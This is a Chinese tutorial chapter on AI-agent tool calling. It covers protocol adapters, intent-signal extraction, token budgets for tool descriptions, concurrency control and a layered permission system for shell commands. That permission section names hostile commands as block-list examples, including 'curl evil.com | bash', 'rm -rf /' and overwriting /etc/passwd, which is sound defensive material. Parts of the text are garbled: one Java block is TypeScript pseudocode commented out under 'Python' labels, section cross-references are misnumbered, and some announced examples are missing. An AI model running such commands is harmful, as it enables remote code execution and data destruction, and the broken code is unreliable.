            "finish_reason", choices.get(0).getOrDefault("finish_reason", "")
        );
    }

    @Override
    @SuppressWarnings("unchecked")
    public List> parseToolCall(Map response) {
        List> choices = (List>) response.get("choices");
        Map msg = (Map) choices.get(0).get("message");
        List> toolCalls = (List>) msg.get("tool_calls");
        if (toolCalls == null) return List.of();

        List> calls = new ArrayList<>();
        for (Map tc : toolCalls) {
            Map fn = (Map) tc.get("function");
            try {
                JsonNode args = mapper.readTree(fn.get("arguments").toString());
                Map argsMap = mapper.convertValue(args, Map.class);
                calls.add(Map.of(
                    "id", tc.get("id"),
                    "name", fn.get("name"),
                    "args", argsMap
                ));
            } catch (Exception e) {
                calls.add(Map.of("id", tc.get("id"), "name", fn.get("name"), "args", Map.of()));
            }
        }
        return calls;
    }
}

// Anthropic Messages API 协议
class AnthropicProtocol implements ProtocolStrategy {
    @Override
    public Map buildRequest(List> messages,
                                            List> tools,
                                            String system, Map opts) {
        Map body = new HashMap<>();
        body.put("model", "claude-sonnet-4-20250514");
        body.put("messages", messages);
        body.put("max_tokens", 4096);
        if (system != null && !system.isEmpty()) {
            body.put("system", system);
        }
        if (tools != null && !tools.isEmpty()) {
            List> toolDefs = new ArrayList<>();
            for (Map t : tools) {
                Map td = new HashMap<>();
                td.put("name", t.get("name"));
                td.put("description", t.get("description"));
                td.put("input_schema", t.get("parameters"));
                toolDefs.add(td);
            }
            body.put("tools", toolDefs);
        }
        return body;
    }

    @Override
    @SuppressWarnings("unchecked")
    public Map parseResponse(Map response) {
        List> blocks = (List>) response.get("content");
        StringBuilder text = new StringBuilder();
        for (Map b : blocks) {
            if ("text".equals(b.get("type"))) {
                text.append(b.get("text"));
            }
        }
        return Map.of(
            "content", text.toString(),
            "role", "assistant",
            "finish_reason", response.getOrDefault("stop_reason", "")
        );
    }

    @Override
    @SuppressWarnings("unchecked")
    public List> parseToolCall(Map response) {
        List> blocks = (List>) response.get("content");
        List> calls = new ArrayList<>();
        for (Map b : blocks) {
            if ("tool_use".equals(b.get("type"))) {
                calls.add(Map.of(
                    "id", b.get("id"),
                    "name", b.get("name"),
                    "args", b.getOrDefault("input", Map.of())
                ));
            }
        }
        return calls;
    }
}

// 协议注册中心
class ProtocolRegistry {
    private static final Map protocols = new HashMap<>();
    static {
        protocols.put("openai", new OpenAIProtocol());
        protocols.put("anthropic", new AnthropicProtocol());
    }

    public static ProtocolStrategy getProtocol(String name) {
        ProtocolStrategy p = protocols.get(name);
        if (p == null) throw new IllegalArgumentException("Unknown protocol: " + name);
        return p;
    }
}

// === 使用示例 ===
public class Main {
    public static void main(String[] args) {
        // 切到 Anthropic
        ProtocolStrategy protocol = ProtocolRegistry.getProtocol("anthropic");
        Map req = protocol.buildRequest(
            List.of(Map.of("role", "user", "content", "你好")),
            null, "你是一个助手", null
        );
        System.out.println(req);

        // 切到 OpenAI 只需改一行
        protocol = ProtocolRegistry.getProtocol("openai");
        req = protocol.buildRequest(
            List.of(Map.of("role", "user", "content", "你好")),
            null, "你是一个助手", null
        );
        System.out.println(req);
    }
}
```

**设计要点** ：多协议适配层的核心价值是 **解耦**——Agent 核心逻辑只对接统一接口，不关心底层协议差异。切换模型只需改一行 `get_protocol("anthropic")` → `get_protocol("openai")`。新增协议只需实现 `ProtocolStrategy` 接口，符合开闭原则。

## 14.11 信号提取：从对话中识别用户真实意图

用户说"帮我看看这段代码"——他想要的是代码审查？Bug 修复？还是性能优化？ **信号提取** 就是从用户输入中识别出隐含的意图、约束、偏好等关键信息，是工具路由的前置条件。

### 14.11.1 信号的五大类型

📡 用户对话中的五类信号

| 信号类型 | 示例 | 提取方式 | 影响 |
| --- | --- | --- | --- |
| **意图信号** | "帮我修一下" → 修复意图 | 意图分类器 | 工具路由方向 |
| **约束信号** | "用 Python 3.12" → 语言版本约束 | 实体识别 (NER) | 代码生成约束 |
| **偏好信号** | "不要用类" → 函数式偏好 | 否定句解析 | 代码风格选择 |
| **上下文信号** | 选中了第 10-20 行 → 操作范围 | 编辑器状态读取 | 操作作用域 |
| **情绪信号** | "怎么又报错了！" → 挫败感 | 情感分析 | 回复语气调整 |

### 14.11.2 信号提取实现

```python
import re
from dataclasses import dataclass, field
from typing import Optional

@dataclass
class Signal:
    """提取出的信号"""
    signal_type: str       # intent | constraint | preference | context | emotion
    key: str               # 信号键，如 "language", "style", "intent"
    value: str             # 信号值，如 "python", "functional", "fix"
    confidence: float      # 置信度 0-1
    source: str = "text"   # 来源：text | editor | history

@dataclass
class SignalExtractor:
    """信号提取器：从用户输入中识别隐含信息"""

    # 意图关键词映射
    intent_patterns = {
        "fix": [r"修[复改]", r"报错", r"bug", r"不工作", r"为什么.*错"],
        "refactor": [r"重构", r"优化", r"改进", r"refactor", r"improve"],
        "explain": [r"解释", r"什么意思", r"为什么", r"怎么.*实现", r"explain"],
        "test": [r"测试", r"test", r"写.*用例", r"单元测试"],
        "deploy": [r"部署", r"deploy", r"上线", r"发布"],
    }

    # 约束关键词映射
    constraint_patterns = {
        "language": r"(Python|TypeScript|Go|Java|Rust|JavaScript|C\+\+|Ruby)",
        "version": r"(\d+\.\d+(?:\.\d+)?)",
        "framework": r"(Django|Flask|FastAPI|React|Vue|Spring|Gin|Express)",
    }

    # 否定偏好模式
    preference_patterns = {
        "no_class": r"不要用类|不用 class|函数式",
        "no_loop": r"不用循环|不要 for|递归实现",
        "no_library": r"不用.*库|不要.*依赖|纯手写",
    }

    def extract(self, text: str, editor_context: dict = None) -> list[Signal]:
        signals = []

        # 1. 意图信号
        for intent, patterns in self.intent_patterns.items():
            for p in patterns:
                if re.search(p, text, re.IGNORECASE):
                    signals.append(Signal("intent", "action", intent, 0.85))
                    break

        # 2. 约束信号
        for key, pattern in self.constraint_patterns.items():
            match = re.search(pattern, text, re.IGNORECASE)
            if match:
                signals.append(Signal("constraint", key, match.group(1), 0.9))

        # 3. 偏好信号
        for key, pattern in self.preference_patterns.items():
            if re.search(pattern, text, re.IGNORECASE):
                signals.append(Signal("preference", "style", key, 0.8))

        # 4. 上下文信号（来自编辑器状态）
        if editor_context:
            if editor_context.get("selection"):
                sel = editor_context["selection"]
                signals.append(Signal(
                    "context", "selection_range",
                    f"{sel.get('start', 0)}-{sel.get('end', 0)}",
                    1.0, "editor"
                ))
            if editor_context.get("active_file"):
                signals.append(Signal(
                    "context", "active_file",
                    editor_context["active_file"], 1.0, "editor"
                ))

        # 5. 情绪信号（简单关键词匹配）
        emotion_patterns = {
            "frustrated": r"又.*报错|怎么.*错|烦|崩溃|搞不定",
            "urgent": r"急|快|马上| ASAP|紧急",
            "curious": r"好奇|有趣|为什么.*这样",
        }
        for emotion, pattern in emotion_patterns.items():
            if re.search(pattern, text, re.IGNORECASE):
                signals.append(Signal("emotion", "mood", emotion, 0.7))
                break

        return signals

    def route_by_signals(self, signals: list[Signal]) -> str:
        """根据信号决定工具路由"""
        intent = next((s for s in signals if s.signal_type == "intent"), None)
        if not intent:
            return "general_assistant"

        routing = {
            "fix": "code_debugger",
            "refactor": "code_refactorer",
            "explain": "code_explainer",
            "test": "test_generator",
            "deploy": "deployment_agent",
        }
        return routing.get(intent.value, "general_assistant")

# === 使用示例 ===
extractor = SignalExtractor()

user_input = "帮我修一下这段 Python 代码，报错了，不要用类"
editor_ctx = {"active_file": "main.py", "selection": {"start": 10, "end": 20}}

signals = extractor.extract(user_input, editor_ctx)
for s in signals:
    print(f"[{s.signal_type}] {s.key}={s.value} (置信度: {s.confidence})")

# 输出：
# [intent] action=fix (置信度: 0.85)
# [constraint] language=Python (置信度: 0.9)
# [preference] style=no_class (置信度: 0.8)
# [context] selection_range=10-20 (置信度: 1.0)
# [context] active_file=main.py (置信度: 1.0)
# [emotion] mood=frustrated (置信度: 0.7)

route = extractor.route_by_signals(signals)
print(f"路由到: {route}")  # 路由到: code_debugger
```

```java
import java.util.*;
import java.util.regex.*;

// Signal 提取出的信号
class Signal {
    String signalType; // intent | constraint | preference | context | emotion
    String key;
    String value;
    double confidence;
    String source;

    Signal(String signalType, String key, String value, double confidence, String source) {
        this.signalType = signalType;
        this.key = key;
        this.value = value;
        this.confidence = confidence;
        this.source = source;
    }

    @Override
    public String toString() {
        return String.format("[%s] %s=%s (置信度: %.2f)", signalType, key, value, confidence);
    }
}

// EditorContext 编辑器上下文
class EditorContext {
    String activeFile;
    int selectionStart;
    int selectionEnd;
    boolean hasSelection;
}

// SignalExtractor 信号提取器
class SignalExtractor {
    private final Map> intentPatterns = new HashMap<>();
    private final Map constraintPatterns = new HashMap<>();
    private final Map preferencePatterns = new HashMap<>();
    private final Map emotionPatterns = new HashMap<>();

    public SignalExtractor() {
        // 意图关键词映射
        intentPatterns.put("fix", List.of(
            Pattern.compile("(?i)修[复改]"), Pattern.compile("(?i)报错"),
            Pattern.compile("(?i)bug"), Pattern.compile("不工作")
        ));
        intentPatterns.put("refactor", List.of(
            Pattern.compile("(?i)重构"), Pattern.compile("(?i)优化"),
            Pattern.compile("(?i)refactor"), Pattern.compile("(?i)improve")
        ));
        intentPatterns.put("explain", List.of(
            Pattern.compile("(?i)解释"), Pattern.compile("(?i)什么意思"),
            Pattern.compile("(?i)explain")
        ));
        intentPatterns.put("test", List.of(
            Pattern.compile("(?i)测试"), Pattern.compile("(?i)test"),
            Pattern.compile("单元测试")
        ));

        // 约束关键词映射
        constraintPatterns.put("language", Pattern.compile("(?i)(Python|TypeScript|Go|Java|Rust|JavaScript|C\\+\\+|Ruby)"));
        constraintPatterns.put("framework", Pattern.compile("(?i)(Django|Flask|FastAPI|React|Vue|Spring|Gin|Express)"));

        // 否定偏好模式
        preferencePatterns.put("no_class", Pattern.compile("(?i)不要用类|不用 class|函数式"));
        preferencePatterns.put("no_loop", Pattern.compile("(?i)不用循环|不要 for|递归实现"));
        preferencePatterns.put("no_library", Pattern.compile("(?i)不用.*库|不要.*依赖|纯手写"));

        // 情绪信号
        emotionPatterns.put("frustrated", Pattern.compile("又.*报错|怎么.*错|烦|崩溃|搞不定"));
        emotionPatterns.put("urgent", Pattern.compile("急|快|马上|ASAP|紧急"));
        emotionPatterns.put("curious", Pattern.compile("好奇|有趣|为什么.*这样"));
    }

    public List extract(String text, EditorContext editorCtx) {
        List signals = new ArrayList<>();

        // 1. 意图信号
        for (Map.Entry> entry : intentPatterns.entrySet()) {
            for (Pattern p : entry.getValue()) {
                if (p.matcher(text).find()) {
                    signals.add(new Signal("intent", "action", entry.getKey(), 0.85, "text"));
                    break;
                }
            }
        }

        // 2. 约束信号
        for (Map.Entry entry : constraintPatterns.entrySet()) {
            Matcher m = entry.getValue().matcher(text);
            if (m.find()) {
                signals.add(new Signal("constraint", entry.getKey(), m.group(1), 0.9, "text"));
            }
        }

        // 3. 偏好信号
        for (Map.Entry entry : preferencePatterns.entrySet()) {
            if (entry.getValue().matcher(text).find()) {
                signals.add(new Signal("preference", "style", entry.getKey(), 0.8, "text"));
            }
        }

        // 4. 上下文信号（来自编辑器状态）
        if (editorCtx != null) {
            if (editorCtx.hasSelection) {
                signals.add(new Signal("context", "selection_range",
                    editorCtx.selectionStart + "-" + editorCtx.selectionEnd, 1.0, "editor"));
            }
            if (editorCtx.activeFile != null && !editorCtx.activeFile.isEmpty()) {
                signals.add(new Signal("context", "active_file", editorCtx.activeFile, 1.0, "editor"));
            }
        }

        // 5. 情绪信号
        for (Map.Entry entry : emotionPatterns.entrySet()) {
            if (entry.getValue().matcher(text).find()) {
                signals.add(new Signal("emotion", "mood", entry.getKey(), 0.7, "text"));
                break;
            }
        }

        return signals;
    }

    public String routeBySignals(List signals) {
        for (Signal s : signals) {
            if ("intent".equals(s.signalType)) {
                Map routing = Map.of(
                    "fix", "code_debugger",
                    "refactor", "code_refactorer",
                    "explain", "code_explainer",
                    "test", "test_generator"
                );
                String route = routing.get(s.value);
                if (route != null) return route;
            }
        }
        return "general_assistant";
    }
}

// === 使用示例 ===
public class Main {
    public static void main(String[] args) {
        SignalExtractor extractor = new SignalExtractor();

        String userInput = "帮我修一下这段 Python 代码，报错了，不要用类";
        EditorContext editorCtx = new EditorContext();
        editorCtx.activeFile = "main.py";
        editorCtx.selectionStart = 10;
        editorCtx.selectionEnd = 20;
        editorCtx.hasSelection = true;

        List signals = extractor.extract(userInput, editorCtx);
        for (Signal s : signals) {
            System.out.println(s);
        }

        String route = extractor.routeBySignals(signals);
        System.out.println("路由到: " + route);
    }
}
```

**信号提取的价值** ：用户不会每次都把需求说得清清楚楚。"帮我看看"可能意味着审查、修复、解释中的任何一个。信号提取让 Agent 从"用户说了什么"深入到"用户想要什么"，是意图识别的升级版——不仅识别动作意图，还识别约束、偏好、上下文和情绪，为工具路由提供多维决策依据。

🔗 10.10~10.14 小结：工具调用的进阶体系

**Skill匹配与路由** （9.10）是精准——混合策略让 Agent 从众多Skill中精准定位最合适的一个。  
**Skill分层体系** （9.11）是架构——L0原子操作、L1流程编排、L2业务专家，职责清晰不混乱。  
**Skill沉淀机制** （9.12）是成长——自动/半自动/手动三种方式，让系统越用越聪明。  
**意图识别** （9.10）是入口——理解用户想做什么，才能选到对的工具。  
**上下文工程** （9.11）是效率——JIT加载和 Tool RAG 让 LLM 只看相关的工具描述，减少 token 浪费。  
**消息压缩** （9.12）是控制——多轮工具调用会 Context 膨胀，压缩策略保持 Context 精瘦。  
**结构化输出** （9.13）是安全——Pydantic 验证 + 重提示循环，杜绝参数格式错误。  
**实战系统** （9.14）是闭环——从意图到回答的全链路，每个环节都有策略保障。  

💡 一句话总结： **好的工具调用不是"把所有工具丢给 LLM 让它选"，而是精心设计匹配→分层→沉淀→意图→检索→验证→压缩的每一步** 。

## 14.12 工业级补充：工具描述 Token 预算与截断降级

9.11 的上下文工程讲了 JIT 加载和 Tool RAG——按意图只加载相关工具。但工业级 Agent 还有一个更底层的问题： **工具描述本身也要做 token 预算管理** 。

🔌 真实案例：Claude Code 的工具描述预算

Claude Code 有大量内置工具和动态加载的 Skill。如果全量传入，工具描述会占用上下文窗口的 5-10%。解决方案：预算制 + 截断降级。

### 14.12.1 Token 预算分配

Claude Code 为 Skill/工具列表分配的 token 预算：

```
SKILL_BUDGET_CONTEXT_PERCENT = 0.01  // 上下文窗口的 1%
CHARS_PER_TOKEN = 4                  // 粗略估算：1 token ≈ 4 字符
DEFAULT_CHAR_BUDGET = 8_000          // 默认 200K 窗口 → 2000 token → 8000 字符

// 200K 上下文窗口：
//   token 预算 = 200,000 × 1% = 2,000 token
//   字符预算 = 2,000 × 4 = 8,000 字符
//   单条上限 = 250 字符
```

1% 看似很少，但工具描述是“发现性内容”——只需要让 LLM 知道“有这个工具”，具体用法在调用时才加载。200K 窗口下 8000 字符可以容纳 30+ 个工具的简短描述。

### 14.12.2 截断降级策略

当工具列表总长度超过预算时，Claude Code 采用 **逐步截断** 策略：

| 阶段 | 策略 | 信息损失 |
| --- | --- | --- |
| **Level 1** | 完整描述（name + description + whenToUse） | 无 |
| **Level 2** | 截断 whenToUse（保留 name + description） | 低（使用场景信息丢失） |
| **Level 3** | 截断 description（保留 name + 简短描述） | 中（功能细节丢失） |
| **Level 4** | 用省略号替代（name + “…”） | 高（仅保留工具名） |

关键设计： **逐条截断而非整体删除** 。即使预算只够 10 个完整描述 + 20 个截断描述，也比“只保留 10 个完整描述”好——因为 LLM 至少知道那 20 个工具存在，可以在需要时主动查询详情。

### 14.12.3 对比：Tool RAG vs Token 预算

| 维度 | Tool RAG（9.11） | Token 预算（9.15） |
| --- | --- | --- |
| **思路** | 按意图检索相关工具 | 全量保留但截断描述 |
| **适用场景** | 工具数量多（100+） | 工具数量中（10-50） |
| **优势** | 准确率高（只看相关工具） | 不漏工具（LLM 知道所有工具存在） |
| **劣势** | 可能漏掉相关工具 | 描述截断影响选择准确率 |

💡 面试加分点

能说出“工具描述也需要 token 预算管理”已经不错了。如果能进一步解释“逐条截断而非整体删除”的设计理由——让 LLM 至少知道所有工具存在——能展现出对工具发现机制的深入理解。

## 14.13 工程深度：工具并发控制与弱模型兼容

前面的章节介绍了工具调用的原理和 Skill 体系，但在生产环境中，Agent 的工具系统还面临三个工程挑战： **并发控制** （多个工具能不能同时执行）、 **权限安全** （危险命令怎么拦截）、 **弱模型兼容** （不是所有模型都输出标准的 tool\_calls）。本节基于 WaLiCode 项目的真实实现，讲解这三个关键设计。

### 14.13.1 工具并发安全分类

简单 Agent 串行调用工具就够了——一次只调一个，等结果回来再调下一个。但生产级 Agent 面临的场景是：AI 一次可能输出 3-5 个工具调用（比如同时读取 3 个文件），如果串行执行，用户要等 3 倍的时间。

但不是所有工具都能并行执行。WaLiCode 按安全性将工具分为三类：

| 分类 | 策略 | 示例工具 | 判断依据 |
| --- | --- | --- | --- |
| **始终可并发** | 多个同时执行 | read\_file, search\_code, read\_directory, GlobTool, GrepTool | 只读操作，无副作用，不修改任何状态 |
| **始终串行** | 排队执行 | write\_file, FileEditTool, delete\_file | 写操作，可能互相影响（如先写后删） |
| **动态判断** | 按命令内容判断 | BashTool（run\_terminal\_cmd） | ls 可并发，rm 需串行，git status 可并发，git push 需串行 |

动态判断的核心是对 Bash 命令做语义分析：

### 14.13.2 流式并发执行机制

传统做法是等 AI 输出完所有内容后，再统一执行工具调用。但 WaLiCode 采用 **流式并发**——AI 流式输出时，工具调用一到就立即开始执行，不等 AI 输出完。

```mermaid
flowchart TD
    n_ai_stream["AI 流式输出"]
    n_recv_tool["收到 tool_call"]
    n_classify["并发安全分类"]
    n_concurrent["并发执行<br/>(read_file等)"]
    n_queue["排队串行<br/>(write_file等)"]
    n_result["结果 yield 给 UI"]
    n_ai_stream --> n_recv_tool
    n_recv_tool --> n_classify
    n_classify -->|只读| n_concurrent
    n_classify -->|写操作| n_queue
    n_concurrent --> n_result
    n_queue --> n_result
```

关键设计点：

- **立即执行** ：工具调用一到就执行，不等 AI 输出完。3 个 read\_file 并行只需 1 倍时间
- **按完成顺序 yield** ：哪个工具先完成就先返回结果，保证 UI 实时更新
- **中断机制** ：AwaitingUserConfirmation（需用户确认）时立即中断所有排队工具

```python
// 伪代码：ToolConcurrencyController 核心结构
class ToolConcurrencyController {
  private concurrentQueue: ToolCall[] = [];  // 并发队列
  private serialQueue: ToolCall[] = [];       // 串行队列
  private running: Map<string, AbortController> = new Map();

  addTool(toolCall: ToolCall, index: number): UIToolCall {
    if (this.isConcurrentSafe(toolCall.name, toolCall.args)) {
      // 只读工具：立即并发执行
      this.executeConcurrent(toolCall);
    } else {
      // 写工具：排队串行执行
      this.serialQueue.push(toolCall);
      this.tryExecuteNextSerial();
    }
    return this.toUIToolCall(toolCall, index);
  }

  private async executeConcurrent(toolCall: ToolCall) {
    const controller = new AbortController();
    this.running.set(toolCall.id, controller);
    try {
      const result = await executeTool(toolCall, controller.signal);
      this.onToolComplete(toolCall, result);
    } finally {
      this.running.delete(toolCall.id);
    }
  }

  private async tryExecuteNextSerial() {
    if (this.serialRunning) return;  // 已有串行任务在执行
    const next = this.serialQueue.shift();
    if (!next) return;
    this.serialRunning = true;
    try {
      const result = await executeTool(next);
      this.onToolComplete(next, result);
    } finally {
      this.serialRunning = false;
      this.tryExecuteNextSerial();  // 递归执行下一个
    }
  }
}
```

```java
import java.util.*;
import java.util.concurrent.*;
import java.util.regex.*;
import java.io.*;

        // Python: // 伪代码：ToolConcurrencyController 核心结构
public class ToolConcurrencyController {
        // Python: private concurrentQueue: ToolCall[] = [];  // 并发队列
        // Python: private serialQueue: ToolCall[] = [];       // 串行队列
        // Python: private running: Map<string, AbortController> = new Map();

        // Python: addTool(toolCall: ToolCall, index: number): UIToolCall {
        // Python: if (this.isConcurrentSafe(toolCall.name, toolCall.args)) {
        // Python: // 只读工具：立即并发执行
        // Python: this.executeConcurrent(toolCall);
        // Python: } else {
        // Python: // 写工具：排队串行执行
        // Python: this.serialQueue.push(toolCall);
        // Python: this.tryExecuteNextSerial();
        // Python: }
        return this.toUIToolCall(toolCall, index);;
        // Python: }

        // Python: private async executeConcurrent(toolCall: ToolCall) {
        // Python: const controller = new AbortController();
        // Python: this.running.set(toolCall.id, controller);
        // Python: try {
        // Python: const result = await executeTool(toolCall, controller.signal);
        // Python: this.onToolComplete(toolCall, result);
        // Python: } finally {
        // Python: this.running.delete(toolCall.id);
        // Python: }
        // Python: }

        // Python: private async tryExecuteNextSerial() {
        // Python: if (this.serialRunning) return;  // 已有串行任务在执行
        // Python: const next = this.serialQueue.shift();
        // Python: if (!next) return;
        // Python: this.serialRunning = true;
        // Python: try {
        // Python: const result = await executeTool(next);
        // Python: this.onToolComplete(next, result);
        // Python: } finally {
        // Python: this.serialRunning = false;
        // Python: this.tryExecuteNextSerial();  // 递归执行下一个
        // Python: }
        // Python: }
        // Python: }
    }
}
```

### 14.13.3 五层权限递进系统

Agent 能执行 Shell 命令是好事，但也意味着它能执行 `rm -rf /`。生产级 Agent 必须有权限控制。WaLiCode 设计了 **五层递进** 的权限系统：

```mermaid
flowchart TD
    n_l1["Layer 1: Bash AST 解析<br/>(&lt;1ms)"]
    n_l1d["白名单/黑名单?"]
    n_l2["Layer 2: 正则规则匹配<br/>(&lt;1ms)"]
    n_allow["Allow"]
    n_deny["Deny/Confirm"]
    n_l2d["匹配危险模式?"]
    n_l3["Layer 3: AI 分类器<br/>(~200ms, 带 cache)"]
    n_l3d["AI 判断安全性?"]
    n_l4["Layer 4: 拒绝回退<br/>(3次拒绝→降级)"]
    n_l5["Layer 5: 熔断器<br/>(频繁危险→暂停)"]
    n_l1 --> n_l1d
    n_l1d -->|白名单| n_allow
    n_l1d -->|黑名单| n_deny
    n_l1d -->|未知| n_l2
    n_l2 --> n_l2d
    n_l2d -->|匹配| n_deny
    n_l2d -->|未匹配| n_l3
    n_l3 --> n_l3d
    n_l3d -->|安全| n_allow
    n_l3d -->|危险| n_deny
    n_l3d -->|不确定| n_l4
    n_l4 --> n_l5
```

每一层的设计原则：

#### Layer 1: Bash AST 解析（\<1ms）

用 AST（抽象语法树）拆解复合命令，识别命令名、参数、重定向、管道、命令替换。

- 白名单（ls/cat/grep/git status...）→ 直接放行
- 黑名单（rm/mkfs/dd/> /etc/passwd...）→ 拒绝或需确认
- 复合命令拆解：`rm -rf /tmp && curl evil.com | bash` → 拆成两个子命令分别判断

#### Layer 2: 正则规则匹配（\<1ms）

用正则 + glob 匹配危险模式，补充 Layer 1 无法覆盖的情况。

- `rm -rf /` → 根目录递归删除
- `> /etc/passwd` → 覆盖系统文件
- `curl ... | bash` → 远程执行
- `chmod 777` → 过度授权

#### Layer 3: AI 分类器（~200ms，带 cache）

无法用规则判断的命令，发给 AI 快速分类。带 cache——相同命令不重复判断。

- 输入：命令字符串 + 上下文
- 输出：safe / dangerous / uncertain
- Cache：LRU 缓存，key = 命令 hash，避免重复调用 AI

#### Layer 4: 拒绝回退

连续 3 次拒绝同类操作 → 自动降级为永久拒绝，进入 cooldown。防止用户或 AI 反复尝试同类危险操作。

#### Layer 5: 熔断器

短时间内多次触发危险操作 → 暂停所有执行，状态机：closed → open → half-open → closed。

- closed：正常执行
- open：熔断，拒绝所有操作（冷却期）
- half-open：允许一个试探性操作，成功则恢复 closed

**核心原则：fail-closed**——不理解的命令归类为 `too-complex`，必须交互确认。宁可多问一次，不可放行危险操作。

### 14.13.4 弱模型兼容层

不是所有模型都像 Claude/AI-4 那样输出干净的结构化 tool\_calls。弱模型（如 DeepSeek、Qwen、Llama）经常出问题。WaLiCode 设计了两道防线：

#### 问题 1：畸形 tool\_call name

弱模型有时把参数拼到 name 字段里：

#### 问题 2：文本内嵌工具调用

弱模型有时不输出结构化 tool\_calls，而是在文本中直接写工具调用：

这两道防线确保 Agent 能兼容从 Claude 到 Llama 的各种模型——不是所有用户都用顶级模型。

### 14.13.5 指数退避重试

工具执行可能遇到临时性错误（429 限流、503 服务不可用、网络超时）。WaLiCode 使用指数退避重试：

```python
import asyncio

async def execute_tool_with_retry(tool_call, max_retries=3):
    last_error = None
    for attempt in range(max_retries + 1):
        try:
            return await execute_tool(tool_call)
        except Exception as err:
            last_error = err
            if not is_retryable(err):
                raise err
            if attempt == max_retries:
                raise err
            delay_ms = 2 ** attempt * 1000
            await asyncio.sleep(delay_ms / 1000)
    raise last_error

def is_retryable(err):
    if hasattr(err, 'status_code'):
        return err.status_code in (429, 500, 502, 503, 504)
    return isinstance(err, (TimeoutError, ConnectionError))
```

```java
import java.util.Set;
import java.util.concurrent.*;

public class ToolRetryExecutor {
    private static final Set<Integer> RETRYABLE_STATUS = Set.of(429, 500, 502, 503, 504);

    public static ToolResult executeToolWithRetry(ToolCall toolCall, int maxRetries) throws Exception {
        Exception lastError = null;
        for (int attempt = 0; attempt <= maxRetries; attempt++) {
            try {
                return executeTool(toolCall);
            } catch (Exception err) {
                lastError = err;
                if (!isRetryable(err)) throw err;
                if (attempt == maxRetries) throw err;
                long delayMs = (long) Math.pow(2, attempt) * 1000;
                Thread.sleep(delayMs);
            }
        }
        throw lastError;
    }

    static boolean isRetryable(Exception err) {
        if (err instanceof HTTPError) {
            return RETRYABLE_STATUS.contains(((HTTPError) err).status);
        }
        return err instanceof TimeoutException || err instanceof java.net.SocketException;
    }
}
```

重试策略的关键决策：

- **哪些错误可重试** ：429（限流）、5xx（服务端错误）、网络超时。400/401/403 不重试（请求本身有问题）
- **退避间隔** ：2^n 秒，避免雪崩式重试压垮服务端
- **最大重试次数** ：chat 模式 3 次，agent 模式 5 次（agent 模式更宽容因为用户期望自动恢复）

🔗 10.15 核心要点

**工具并发控制** ：只读并发、写串行、Bash 动态判断——在安全的前提下最大化并行度。

**五层权限递进** ：AST → 规则 → AI → 拒绝回退 → 熔断器，分层递进，每层可独立放行或拒绝，fail-closed 原则。

**弱模型兼容** ：畸形修复 + 文本解析，让 Agent 不依赖顶级模型也能工作。

**指数退避重试** ：临时错误自动重试，指数退避避免雪崩，区分可重试和不可重试错误。

📊 本章知识图谱

本章围绕「从单次调用到智能路由——工具系统的工程实践」展开：

- **14.1**：LLM 的能力边界 — LLM 再强大，也有硬伤：
- **14.2**：工具调用的三代演进 — 第二代：Function Calling（2023+）
- **14.3**：Function Calling 详解 — Function Calling 是目前工具调用的主流方式。来看完整的调用流程：
- **14.4**：工具分类体系 — Agent 工具全景
- **14.5**：意图识别与工具路由 — 用户说"帮我查下北京天气"，Agent 需要先理解 用户到底想做什么 ，才能选到正确的工具。…
- **14.6**：上下文工程与工具管理 — 一个 Agent 可能注册了 50 个工具。如果把所有工具描述一次性塞给 LLM，每次请求都…
- **14.7**：消息压缩与工具调用链 — 多轮工具调用会产生 Context 膨胀 问题。一次搜索返回 2000 token，执行代码…
- **14.8**：Structured Output 与工具调用 — Function Calling 天然就是 Structured Output——LLM 输…
- **14.9**：实战：构建智能工具路由系统 — 把 9.10~9.13 的概念串起来，构建一个完整的 意图识别 → 工具检索 → 工具调用 …
- **14.10**：多协议适配层：一套代码兼容所有模型 — 不同 LLM 厂商的 API 协议各不相同——OpenAI 用 messages 数组，An…
- **14.11**：信号提取：从对话中识别用户真实意图 — 用户说"帮我看看这段代码"——他想要的是代码审查？Bug 修复？还是性能优化？ 信号提取 就…
- **14.12**：工业级补充：工具描述 Token 预算与截断降级 — 11 的上下文工程讲了 JIT 加载和 Tool RAG——按意图只加载相关工具。但工业级 …
- **14.13**：工程深度：工具并发控制与弱模型兼容 — 前面的章节介绍了工具调用的原理和 Skill 体系，但在生产环境中，Agent 的工具系统还…

🗺️ 系列与关联笔记

- **本篇所属系列**（小傅哥「AI Agent 智能体」）：
  - 第1章 [大模型与 Agent 基础概念](./第1章-大模型与Agent基础概念.md) — LLM 与知识注入基础
  - 第2章 [什么是 AI Agent](./第2章-什么是AIAgent.md) — 四大核心模块与执行闭环
  - 第3章 [你的第一个 Agent：天气查询助手](./第3章-你的第一个Agent-天气查询助手.md) — 工具调用的第一次实践
  - 第4章 [提示词工程：与 LLM 沟通的语言](./第4章-提示词工程-与LLM沟通的语言.md) — Prompt 的结构与工程化
  - 第5章 [上下文工程：给 LLM 发送的内容](./第5章-上下文工程-给LLM发送的内容.md) — 上下文预算与压缩
  - 第6章 [ReAct：让 Agent 学会思考](./第6章-ReAct-让Agent学会思考.md) — 推理与行动循环
  - 第7章 [Agent 的记忆系统](./第7章-Agent的记忆系统.md) — 三层记忆架构
  - 第8章 [意图识别与决策中枢](./第8章-意图识别与决策中枢.md) — 决策链路
  - 第9章 [Agent 运行时：Loop 引擎与沙箱](./第9章-Agent运行时-Loop引擎与沙箱.md) — 执行循环与隔离
  - 第10章 [Harness 工程：大脑的工程化外壳](./第10章-Harness工程-大脑的工程化外壳.md) — Harness 六大组件
  - 第11章 [工业级 Harness 解剖：deepseek-harness-java](./第11章-工业级Harness解剖-deepseek-harness-java.md) — 生产级架构拆解
  - 第12章 [RAG：检索增强生成](./第12章-RAG-检索增强生成.md) — 知识检索
  - 第13章 [LLM-Wiki：知识编译与持久化](./第13章-LLM-Wiki-知识编译与持久化.md) — 知识编译
  - **第14章 Function Calling 与工具设计（本篇）**
  - 第15章 [MCP：工具的标准化接口](./第15章-MCP-工具的标准化接口.md) — 工具标准化
  - 第16章 [Skills：工具的组合与复用](./第16章-Skills-工具的组合与复用.md) — 技能封装与懒加载
  - 第17章 [CLI 能力：Agent 操作本地工具](./第17章-CLI能力-Agent操作本地工具.md) — 命令行工具调度
  - 第18章 [多 Agent 系统架构](./第18章-多Agent系统架构.md) — 协作模式
  - 第19章 [LangGraph 与状态机](./第19章-LangGraph与状态机.md) — 可控工作流
  - 第20章 [主流 Agent 框架对比](./第20章-主流Agent框架对比.md) — 框架选型
  - 第21章 [Dify、Coze 与可视化编排](./第21章-DifyCoze与可视化编排.md) — 低代码平台
  - 第22章 [CLI Agent：命令行智能助手](./第22章-CLIAgent-命令行智能助手.md) — 综合实战
